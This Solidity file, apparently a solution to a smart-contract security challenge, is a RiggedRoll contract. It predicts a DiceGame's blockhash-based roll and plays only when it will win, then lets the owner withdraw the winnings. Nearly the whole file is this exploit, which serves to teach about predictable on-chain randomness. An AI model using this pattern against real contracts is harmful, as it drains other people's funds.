pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "hardhat/console.sol";
import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    DiceGame public diceGame;

    // Constructor: Set the DiceGame address and Owner
    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    // Function to allow the contract to receive ETH (Funding)
    receive() external payable {}

    // The Attack Function
    function riggedRoll() public {
        // 1. Check if this contract has enough ETH to play (min 0.002 ETH)
        require(address(this).balance >= .002 ether, "Not enough ETH to roll");

        // 2. Predict the outcome (Copy logic from DiceGame.sol)
        // We read the 'nonce' from the DiceGame contract directly
        bytes32 prevHash = blockhash(block.number - 1);
        uint256 nonce = diceGame.nonce();
        
        // Calculate the hash exactly like DiceGame does
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), nonce));
        uint256 roll = uint256(hash) % 16;

        console.log("THE ROLL IS:", roll);

        // 3. Only play if we are going to win (Roll <= 5)
        require(roll <= 5, "THE ROLL IS RIGGED! I only roll winning numbers.");

        // 4. Call the game contract and send 0.002 ETH
        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Function to withdraw winnings
    function withdraw(address _addr, uint256 _amount) public onlyOwner {
        (bool sent, ) = _addr.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }
}
